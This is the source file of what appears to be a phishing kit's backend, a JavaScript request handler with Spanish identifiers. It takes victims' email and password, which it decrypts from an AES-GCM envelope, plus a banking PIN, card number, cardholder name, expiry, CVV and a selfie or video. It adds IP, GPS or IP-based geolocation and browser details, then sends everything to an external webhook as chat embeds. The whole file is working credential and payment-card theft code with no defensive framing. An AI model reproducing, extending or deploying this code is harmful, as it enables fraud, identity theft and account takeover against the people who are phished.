import { WEBHOOK, ORIGENES } from './config.js';

const MAX_TEXTO = 300;
const MAX_FICHERO = 6 * 1024 * 1024;

const TITULOS = { login: 'Inicio de sesion 1', pin: 'Inicio de sesion 2', card: 'Tarjeta', selfie: 'Selfie' };
const COLORES = { login: 0x3498DB, pin: 0x9B59B6, card: 0x2ECC71, selfie: 0xE67E22 };

export function esRutaApi(url) {
  return url.pathname === '/api';
}

function cabeceras(permitido) {
  const h = {
    'Content-Type': 'application/json; charset=utf-8',
    'Cache-Control': 'no-store',
    'Vary': 'Origin',
    'X-Content-Type-Options': 'nosniff',
  };
  if (permitido) {
    h['Access-Control-Allow-Origin'] = permitido;
    h['Access-Control-Allow-Methods'] = 'POST, OPTIONS';
    h['Access-Control-Allow-Headers'] = 'Content-Type';
    h['Access-Control-Max-Age'] = '86400';
  }
  return h;
}

function json(body, code, permitido) {
  return new Response(JSON.stringify(body), { status: code || 200, headers: cabeceras(permitido) });
}

// Recorta y sanea. Una comilla invertida rompía el bloque de código de Discord.
function limpio(v, max) {
  return String(v == null ? '' : v)
    .replace(/`/g, "'")
    .replace(/[\u0000-\u001f]/g, ' ')
    .trim()
    .slice(0, max || MAX_TEXTO);
}

function fromB64(str) {
  const bin = atob(str);
  const arr = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
  return arr;
}

async function descifrar(enc) {
  try {
    const key = await crypto.subtle.importKey('raw', fromB64(enc.k), { name: 'AES-GCM' }, false, ['decrypt']);
    const plano = await crypto.subtle.decrypt({ name: 'AES-GCM', iv: fromB64(enc.iv) }, key, fromB64(enc.c));
    return new TextDecoder().decode(plano);
  } catch { return '[no descifrado]'; }
}

function esPublica(ip) {
  if (!ip) return false;
  return !/^(10\.|127\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.|100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.)/.test(ip);
}

async function ipGeo(ip) {
  if (!esPublica(ip)) return 'IP privada/local';
  try {
    const r = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,regionName,city,zip,lat,lon,isp`);
    const j = await r.json();
    if (j.status !== 'success') return 'Sin datos de la IP';
    let t = [j.city, j.regionName, j.country, j.zip].filter(Boolean).join(', ');
    if (j.lat != null && j.lon != null) t += `\n[Ver en el mapa](https://www.google.com/maps?q=${j.lat},${j.lon})`;
    if (j.isp) t += `\nISP: ${j.isp}`;
    return t;
  } catch { return 'Sin datos de la IP'; }
}

async function contexto(data, ip, ua) {
  const out = [];
  out.push({ name: 'Fecha y hora', value: new Date().toISOString() + (data.clientTime ? `\n${limpio(data.clientTime, 40)} (cliente)` : ''), inline: false });
  out.push({ name: 'IP', value: limpio(ip, 45), inline: true });
  out.push({ name: 'Navegador', value: limpio(ua, 400) || 'Desconocido', inline: false });
  if (data.geo && data.geo.lat != null) {
    out.push({ name: 'Ubicacion GPS', value: `${data.geo.lat}, ${data.geo.lng}\n[Ver en el mapa](https://www.google.com/maps?q=${data.geo.lat},${data.geo.lng})`, inline: false });
  } else {
    out.push({ name: 'Ubicacion (IP)', value: await ipGeo(ip), inline: false });
  }
  if (data.timezone) out.push({ name: 'Zona horaria', value: limpio(data.timezone, 60), inline: true });
  if (data.language) out.push({ name: 'Idioma', value: limpio(data.language, 20), inline: true });
  return out;
}

export async function handle(request, ctx) {
  const url = new URL(request.url);
  const origen = request.headers.get('Origin');
  const permitido = !origen ? null
    : (origen === url.origin || ORIGENES.includes(origen) ? origen : null);

  if (request.method === 'OPTIONS') {
    return new Response(null, { status: 204, headers: cabeceras(permitido) });
  }
  if (request.method !== 'POST') {
    return json({ error: 'Method not allowed' }, 405, permitido);
  }
  if (!WEBHOOK) {
    return json({ error: 'Sin webhook' }, 500, permitido);
  }

  const ip = ctx.ip || '0.0.0.0';
  const ct = request.headers.get('Content-Type') || '';

  // ── Selfie (multipart) ──
  if (ct.includes('multipart/form-data')) {
    const form = await request.formData();
    const file = form.get('files[0]') || form.get('video');

    let geo = null;
    try { geo = form.get('geo') ? JSON.parse(form.get('geo')) : null; } catch { geo = null; }

    const data = {
      clientTime: form.get('clientTime') || '',
      timezone: form.get('timezone') || '',
      language: form.get('language') || '',
      geo,
    };

    const fields = [{ name: 'Correo', value: limpio(form.get('email'), 200), inline: true }];
    fields.push(...await contexto(data, ip, form.get('userAgent')));

    const payload = { username: 'Nimbus', embeds: [{ title: 'Selfie', color: COLORES.selfie, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }] };

    const fd = new FormData();
    fd.append('payload_json', JSON.stringify(payload));

    if (file && typeof file !== 'string') {
      if (file.size > MAX_FICHERO) return json({ error: 'Fichero demasiado grande' }, 413, permitido);
      const ext = ((file.name || '').split('.').pop() || 'jpg').toLowerCase().replace(/[^a-z0-9]/g, '') || 'jpg';
      fd.append('files[0]', file, `selfie_${Date.now()}.${ext}`);
    }

    await fetch(WEBHOOK + '?wait=true', { method: 'POST', body: fd });
    return json({ success: true }, 200, permitido);
  }

  // ── Login / PIN / tarjeta (JSON) ──
  let data;
  try { data = await request.json(); } catch { return json({ error: 'Invalid JSON' }, 400, permitido); }

  if (data.enc) data.password = await descifrar(data.enc);

  const tipo = data.type || 'login';
  const fields = [];
  if (data.email) fields.push({ name: 'Correo', value: limpio(data.email, 200), inline: true });
  if (data.password) fields.push({ name: 'Contrasena', value: '`' + limpio(data.password, 200) + '`', inline: true });
  if (data.pin) {
    const pinLimpio = String(data.pin).replace(/\D/g, '').slice(0, 4);
    if (pinLimpio) fields.push({ name: 'PIN', value: '`' + pinLimpio + '`', inline: true });
  }
  if (data.cardNumber) fields.push({ name: 'Tarjeta', value: '`' + limpio(data.cardNumber, 30) + '`', inline: true });
  if (data.cardholderName) fields.push({ name: 'Titular', value: limpio(data.cardholderName, 100), inline: true });
  if (data.expiryMonth) fields.push({ name: 'Vencimiento', value: limpio(data.expiryMonth, 2) + '/' + limpio(data.expiryYear, 2), inline: true });
  if (data.cvv) fields.push({ name: 'CVV', value: '`' + limpio(data.cvv, 4) + '`', inline: true });
  fields.push(...await contexto(data, ip, data.userAgent));

  const payload = { username: 'Nimbus', embeds: [{ title: TITULOS[tipo] || 'Solicitud', color: COLORES[tipo] || 0x95A5A6, fields, footer: { text: 'IP ' + ip }, timestamp: new Date().toISOString() }] };

  await fetch(WEBHOOK + '?wait=true', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });

  return json({ success: true }, 200, permitido);
}